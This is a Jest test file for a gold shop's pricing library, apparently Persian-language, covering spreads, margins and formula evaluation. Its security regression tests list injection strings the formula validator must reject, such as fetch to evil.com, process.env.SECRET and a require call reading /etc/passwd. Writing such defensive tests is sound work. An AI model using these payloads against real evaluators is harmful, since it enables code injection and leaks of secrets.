import { getPriceQuote, getEffectiveTradePrice, isPricingFormulaSafe, evaluateFormula } from '@/lib/pricing'
import prisma from '@/lib/prisma'

// Mock Prisma
jest.mock('@/lib/prisma', () => {
  const prismaMock = {
    product: {
      findUnique: jest.fn()
    },
    priceConfig: {
      findFirst: jest.fn()
    },
    productPriceSet: {
      findFirst: jest.fn()
    }
  }

  return {
    __esModule: true,
    default: prismaMock,
    prisma: prismaMock
  }
})

const mockPrisma = prisma as jest.Mocked<typeof prisma>

describe('Pricing Functions', () => {
  beforeEach(() => {
    jest.clearAllMocks()
  })

  describe('getPriceQuote', () => {
    it('should return base price when no config exists', async () => {
      const mockProduct = {
        id: 'product-123',
        name: 'طلا 18 عیار'
      }

      mockPrisma.product.findUnique.mockResolvedValue(mockProduct as any)
      // Mock all three config queries (buy, sell, neutral) - all return null
      mockPrisma.priceConfig.findFirst
        .mockResolvedValueOnce(null) // buyConfig
        .mockResolvedValueOnce(null) // sellConfig
        .mockResolvedValueOnce(null) // neutralConfig

      const quote = await getPriceQuote({
        productId: 'product-123',
        side: 'BUY'
      })

      expect(quote.price).toBe(2500) // Default base price
      expect(quote.components).toBeDefined()
      expect(quote.components?.base).toBe(2500)
    })

    it('should return fixed price when mode is FIXED', async () => {
      const mockProduct = {
        id: 'product-123',
        name: 'طلا 18 عیار'
      }

      const mockConfig = {
        id: 'config-123',
        productId: 'product-123',
        mode: 'FIXED',
        fixedPrice: 3000000,
        active: true,
        status: 'PUBLISHED',
        rates: {}
      }

      mockPrisma.product.findUnique.mockResolvedValue(mockProduct as any)
      // Mock: buyConfig returns the config, sellConfig and neutralConfig return null
      mockPrisma.priceConfig.findFirst
        .mockResolvedValueOnce(mockConfig as any) // buyConfig
        .mockResolvedValueOnce(null) // sellConfig
        .mockResolvedValueOnce(null) // neutralConfig

      const quote = await getPriceQuote({
        productId: 'product-123',
        side: 'BUY'
      })

      expect(quote.price).toBe(3000000)
      expect(quote.components?.mode).toBe('FIXED')
    })

    it('should throw error when product not found', async () => {
      mockPrisma.product.findUnique.mockResolvedValue(null)

      await expect(
        getPriceQuote({
          productId: 'non-existent',
          side: 'BUY'
        })
      ).rejects.toThrow('product_not_found')
    })

    it('should throw error when product is unavailable', async () => {
      const mockProduct = {
        id: 'product-123',
        name: 'طلا 18 عیار'
      }

      const mockConfig = {
        id: 'config-123',
        productId: 'product-123',
        available: false,
        active: true,
        status: 'PUBLISHED',
        rates: {}
      }

      mockPrisma.product.findUnique.mockResolvedValue(mockProduct as any)
      // Mock: buyConfig returns unavailable config
      mockPrisma.priceConfig.findFirst
        .mockResolvedValueOnce(mockConfig as any) // buyConfig
        .mockResolvedValueOnce(null) // sellConfig
        .mockResolvedValueOnce(null) // neutralConfig

      await expect(
        getPriceQuote({
          productId: 'product-123',
          side: 'BUY'
        })
      ).rejects.toThrow('unavailable')
    })

    it('should apply margin percentage correctly', async () => {
      const mockProduct = {
        id: 'product-123',
        name: 'طلا 18 عیار'
      }

      const mockConfig = {
        id: 'config-123',
        productId: 'product-123',
        active: true,
        status: 'PUBLISHED',
        rates: {
          BASE: 2500,
          MARGIN_PCT: 10
        }
      }

      mockPrisma.product.findUnique.mockResolvedValue(mockProduct as any)
      // Mock: buyConfig returns the config with margin
      mockPrisma.priceConfig.findFirst
        .mockResolvedValueOnce(mockConfig as any) // buyConfig
        .mockResolvedValueOnce(null) // sellConfig
        .mockResolvedValueOnce(null) // neutralConfig

      const quote = await getPriceQuote({
        productId: 'product-123',
        side: 'BUY'
      })

      expect(quote.price).toBe(2750) // 2500 + (2500 * 0.1)
      expect(quote.components?.margin).toBe(250)
    })

    it('should apply buy spread correctly', async () => {
      const mockProduct = {
        id: 'product-123',
        name: 'طلا 18 عیار'
      }

      const mockConfig = {
        id: 'config-123',
        productId: 'product-123',
        active: true,
        status: 'PUBLISHED',
        buySpread: 100,
        buySpreadType: 'FIXED',
        rates: {
          BASE: 2500
        }
      }

      mockPrisma.product.findUnique.mockResolvedValue(mockProduct as any)
      // Mock: buyConfig returns the config with buySpread
      mockPrisma.priceConfig.findFirst
        .mockResolvedValueOnce(mockConfig as any) // buyConfig
        .mockResolvedValueOnce(null) // sellConfig
        .mockResolvedValueOnce(null) // neutralConfig

      const quote = await getPriceQuote({
        productId: 'product-123',
        side: 'BUY'
      })

      expect(quote.price).toBe(2600) // 2500 + 100
      expect(quote.components?.buySpread).toBe(100)
    })

    it('should apply sell spread correctly', async () => {
      const mockProduct = {
        id: 'product-123',
        name: 'طلا 18 عیار'
      }

      const mockConfig = {
        id: 'config-123',
        productId: 'product-123',
        active: true,
        status: 'PUBLISHED',
        sellSpread: 50,
        sellSpreadType: 'FIXED',
        rates: {
          BASE: 2500
        }
      }

      mockPrisma.product.findUnique.mockResolvedValue(mockProduct as any)
      // Mock: sellConfig returns the config with sellSpread
      mockPrisma.priceConfig.findFirst
        .mockResolvedValueOnce(null) // buyConfig
        .mockResolvedValueOnce(mockConfig as any) // sellConfig
        .mockResolvedValueOnce(null) // neutralConfig

      const quote = await getPriceQuote({
        productId: 'product-123',
        side: 'SELL'
      })

      expect(quote.price).toBe(2450) // 2500 - 50
      expect(quote.components?.sellSpread).toBe(50)
    })

    it('should apply percentage-based buy spread', async () => {
      const mockProduct = {
        id: 'product-123',
        name: 'طلا 18 عیار'
      }

      const mockConfig = {
        id: 'config-123',
        productId: 'product-123',
        active: true,
        status: 'PUBLISHED',
        buySpread: 5,
        buySpreadType: 'PERCENT',
        rates: {
          BASE: 2500
        }
      }

      mockPrisma.product.findUnique.mockResolvedValue(mockProduct as any)
      // Mock: buyConfig returns the config with percentage buySpread
      mockPrisma.priceConfig.findFirst
        .mockResolvedValueOnce(mockConfig as any) // buyConfig
        .mockResolvedValueOnce(null) // sellConfig
        .mockResolvedValueOnce(null) // neutralConfig

      const quote = await getPriceQuote({
        productId: 'product-123',
        side: 'BUY'
      })

      expect(quote.price).toBe(2625) // 2500 + (2500 * 0.05)
    })

    it('should apply percentage-based sell spread', async () => {
      const mockProduct = {
        id: 'product-123',
        name: 'طلا 18 عیار'
      }

      const mockConfig = {
        id: 'config-123',
        productId: 'product-123',
        active: true,
        status: 'PUBLISHED',
        sellSpread: 3,
        sellSpreadType: 'PERCENT',
        rates: {
          BASE: 2500
        }
      }

      mockPrisma.product.findUnique.mockResolvedValue(mockProduct as any)
      // Mock: sellConfig returns the config with percentage sellSpread
      mockPrisma.priceConfig.findFirst
        .mockResolvedValueOnce(null) // buyConfig
        .mockResolvedValueOnce(mockConfig as any) // sellConfig
        .mockResolvedValueOnce(null) // neutralConfig

      const quote = await getPriceQuote({
        productId: 'product-123',
        side: 'SELL'
      })

      expect(quote.price).toBe(2425) // 2500 - (2500 * 0.03)
    })

    it('should evaluate formula correctly', async () => {
      const mockProduct = {
        id: 'product-123',
        name: 'طلا 18 عیار'
      }

      const mockConfig = {
        id: 'config-123',
        productId: 'product-123',
        active: true,
        status: 'PUBLISHED',
        formula: 'BASE + LABOR + COMMISSION',
        rates: {
          BASE: 2500,
          LABOR: 50,
          COMMISSION: 100
        }
      }

      mockPrisma.product.findUnique.mockResolvedValue(mockProduct as any)
      // Mock: buyConfig returns the config with formula
      mockPrisma.priceConfig.findFirst
        .mockResolvedValueOnce(mockConfig as any) // buyConfig
        .mockResolvedValueOnce(null) // sellConfig
        .mockResolvedValueOnce(null) // neutralConfig

      const quote = await getPriceQuote({
        productId: 'product-123',
        side: 'BUY'
      })

      expect(quote.price).toBe(2650) // 2500 + 50 + 100
      expect(quote.formula).toBe('BASE + LABOR + COMMISSION')
    })

    it('should handle formula with Persian tokens', async () => {
      const mockProduct = {
        id: 'product-123',
        name: 'طلا 18 عیار'
      }

      const mockConfig = {
        id: 'config-123',
        productId: 'product-123',
        active: true,
        status: 'PUBLISHED',
        formula: 'پایه + اجرت + کارمزد',
        rates: {
          BASE: 2500,
          LABOR: 50,
          COMMISSION: 100
        }
      }

      mockPrisma.product.findUnique.mockResolvedValue(mockProduct as any)
      // Mock: buyConfig returns the config with Persian formula
      mockPrisma.priceConfig.findFirst
        .mockResolvedValueOnce(mockConfig as any) // buyConfig
        .mockResolvedValueOnce(null) // sellConfig
        .mockResolvedValueOnce(null) // neutralConfig

      const quote = await getPriceQuote({
        productId: 'product-123',
        side: 'BUY'
      })

      expect(quote.price).toBe(2650)
    })

    it('should respect date range in price config', async () => {
      const mockProduct = {
        id: 'product-123',
        name: 'طلا 18 عیار'
      }

      const now = new Date('2024-06-15')
      const mockConfig = {
        id: 'config-123',
        productId: 'product-123',
        active: true,
        status: 'PUBLISHED',
        startsAt: new Date('2024-06-01'),
        endsAt: new Date('2024-06-30'),
        rates: {
          BASE: 2500
        }
      }

      mockPrisma.product.findUnique.mockResolvedValue(mockProduct as any)
      // Mock: buyConfig returns the config with date range
      mockPrisma.priceConfig.findFirst
        .mockResolvedValueOnce(mockConfig as any) // buyConfig
        .mockResolvedValueOnce(null) // sellConfig
        .mockResolvedValueOnce(null) // neutralConfig

      const quote = await getPriceQuote({
        productId: 'product-123',
        side: 'BUY',
        now
      })

      expect(quote.price).toBe(2500)
    })
  })

  describe('getEffectiveTradePrice - BUY vs SELL semantics', () => {
    const basePrice = 2500000 // 2.5M toman per gram

    it('should use BUY config (higher price) when customer wants to BUY', () => {
      const buyConfig = {
        id: 'buy-config',
        side: 'BUY' as const,
        buySpread: 100000, // 100K spread
        buySpreadType: 'FIXED' as const,
        rates: { BASE: basePrice },
        available: true,
        active: true,
        mode: 'SPOT',
        status: 'PUBLISHED'
      } as any

      const sellConfig = {
        id: 'sell-config',
        side: 'SELL' as const,
        sellSpread: 50000, // 50K spread
        sellSpreadType: 'FIXED' as const,
        rates: { BASE: basePrice },
        available: true,
        active: true,
        mode: 'SPOT',
        status: 'PUBLISHED'
      } as any

      const result = getEffectiveTradePrice({
        side: 'BUY',
        basePrice,
        buyConfig,
        sellConfig,
        quantity: 10
      })

      // Customer BUY → Shop SELLS → Higher price (base + buySpread)
      expect(result.price).toBe(2600000) // 2500000 + 100000
      expect(result.components.buySpread).toBe(100000)
    })

    it('should use SELL config (lower price) when customer wants to SELL', () => {
      const buyConfig = {
        id: 'buy-config',
        side: 'BUY' as const,
        buySpread: 100000,
        buySpreadType: 'FIXED' as const,
        rates: { BASE: basePrice },
        available: true,
        active: true,
        mode: 'SPOT',
        status: 'PUBLISHED'
      } as any

      const sellConfig = {
        id: 'sell-config',
        side: 'SELL' as const,
        sellSpread: 50000,
        sellSpreadType: 'FIXED' as const,
        rates: { BASE: basePrice },
        available: true,
        active: true,
        mode: 'SPOT',
        status: 'PUBLISHED'
      } as any

      const result = getEffectiveTradePrice({
        side: 'SELL',
        basePrice,
        buyConfig,
        sellConfig,
        quantity: 10
      })

      // Customer SELL → Shop BUYS → Lower price (base - sellSpread)
      expect(result.price).toBe(2450000) // 2500000 - 50000
      expect(result.components.sellSpread).toBe(50000)
    })

    it('should ensure BUY price is higher than SELL price for same product', () => {
      const buyConfig = {
        id: 'buy-config',
        side: 'BUY' as const,
        buySpread: 100000,
        buySpreadType: 'FIXED' as const,
        rates: { BASE: basePrice },
        available: true,
        active: true,
        mode: 'SPOT',
        status: 'PUBLISHED'
      } as any

      const sellConfig = {
        id: 'sell-config',
        side: 'SELL' as const,
        sellSpread: 50000,
        sellSpreadType: 'FIXED' as const,
        rates: { BASE: basePrice },
        available: true,
        active: true,
        mode: 'SPOT',
        status: 'PUBLISHED'
      } as any

      const buyResult = getEffectiveTradePrice({
        side: 'BUY',
        basePrice,
        buyConfig,
        sellConfig,
        quantity: 10
      })

      const sellResult = getEffectiveTradePrice({
        side: 'SELL',
        basePrice,
        buyConfig,
        sellConfig,
        quantity: 10
      })

      // BUY price should be higher than SELL price
      expect(buyResult.price).toBeGreaterThan(sellResult.price)
      expect(buyResult.price).toBe(2600000) // 2500000 + 100000
      expect(sellResult.price).toBe(2450000) // 2500000 - 50000
    })

    it('should fallback to neutral config when side-specific config is missing', () => {
      const neutralConfig = {
        id: 'neutral-config',
        side: null,
        rates: { BASE: basePrice, MARGIN_PCT: 5 },
        available: true,
        active: true,
        mode: 'SPOT',
        status: 'PUBLISHED'
      } as any

      const result = getEffectiveTradePrice({
        side: 'SELL',
        basePrice,
        buyConfig: null,
        sellConfig: null,
        neutralConfig,
        quantity: 10
      })

      // Should use neutral config with margin
      const expectedMargin = basePrice * 0.05
      expect(result.price).toBe(basePrice + expectedMargin)
      expect(result.components.margin).toBe(expectedMargin)
    })
  })
})

describe('isPricingFormulaSafe - security regression tests', () => {
  // Safe formulas that must be accepted
  it('accepts a simple valid formula', () => {
    expect(isPricingFormulaSafe('BASE + LABOR')).toBe(true)
  })

  it('accepts Persian tokens after normalization', () => {
    expect(isPricingFormulaSafe('پایه + اجرت')).toBe(true)
  })

  it('accepts numeric literals and operators', () => {
    expect(isPricingFormulaSafe('BASE * 1.05 + 100')).toBe(true)
  })

  it('accepts parentheses', () => {
    expect(isPricingFormulaSafe('(BASE + LABOR) * 1.1')).toBe(true)
  })

  // Malicious / unsafe formulas that must be rejected
  it('rejects lowercase identifier (potential global access)', () => {
    expect(isPricingFormulaSafe('process.env.SECRET')).toBe(false)
  })

  it('rejects dotted member access', () => {
    expect(isPricingFormulaSafe('BASE.toString()')).toBe(false)
  })

  it('rejects lowercase function call', () => {
    expect(isPricingFormulaSafe('fetch("http://evil.com")')).toBe(false)
  })

  it('rejects require() call', () => {
    expect(isPricingFormulaSafe('require("fs").readFileSync("/etc/passwd")')).toBe(false)
  })

  it('rejects lowercase global identifier', () => {
    expect(isPricingFormulaSafe('globalThis')).toBe(false)
  })

  it('rejects unknown uppercase identifier', () => {
    expect(isPricingFormulaSafe('UNKNOWN_VAR + BASE')).toBe(false)
  })

  it('rejects formula with percent sign (not a JS operator)', () => {
    expect(isPricingFormulaSafe('BASE % 100')).toBe(false)
  })

  it('rejects empty string', () => {
    expect(isPricingFormulaSafe('')).toBe(false)
  })
})

describe('evaluateFormula - security and correctness', () => {
  it('evaluates a simple addition', () => {
    expect(evaluateFormula('BASE + LABOR', { BASE: 2500, LABOR: 50 })).toBe(2550)
  })

  it('evaluates multiplication', () => {
    expect(evaluateFormula('BASE * 2', { BASE: 100 })).toBe(200)
  })

  it('evaluates nested parentheses', () => {
    expect(evaluateFormula('(BASE + LABOR) * 2', { BASE: 100, LABOR: 50 })).toBe(300)
  })

  it('evaluates unary negation', () => {
    expect(evaluateFormula('BASE + -DISCOUNT', { BASE: 100, DISCOUNT: 20 })).toBe(80)
  })

  it('throws on unsafe formula', () => {
    expect(() => evaluateFormula('process.env.X', { BASE: 0 })).toThrow()
  })

  it('throws on division by zero', () => {
    expect(() => evaluateFormula('BASE / 0', { BASE: 100 })).toThrow('division_by_zero')
  })

  it('throws on unknown variable', () => {
    expect(() => evaluateFormula('BASE + UNKNOWN', { BASE: 100 })).toThrow('unknown_variable:UNKNOWN')
  })
})
